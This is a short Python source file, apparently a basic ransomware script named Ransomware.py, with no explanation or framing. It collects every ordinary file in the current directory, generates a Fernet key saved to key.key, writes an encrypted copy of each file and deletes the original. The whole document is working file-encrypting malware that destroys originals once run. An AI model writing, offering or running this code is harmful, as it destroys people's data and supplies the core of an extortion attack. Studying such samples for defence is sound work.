import os
from cryptography.fernet import Fernet

files = []

for file in os.listdir():
    if file in ('Ransomware.py', 'key.key', 'decrypter.py'):
        continue
    if file.endswith('.encrypted'):
        continue
    if os.path.isfile(file):
        files.append(file)

key = Fernet.generate_key()
with open("key.key", "wb") as thekey:
    thekey.write(key)

fernet = Fernet(key)

for file in files:
    with open(file, "rb") as thefile:
        content = thefile.read()
    encrypted_content = fernet.encrypt(content)
    new_filename = file + ".encrypted"
    with open(new_filename, "wb") as encrypted_file:
        encrypted_file.write(encrypted_content)
    os.remove(file)

    
    
    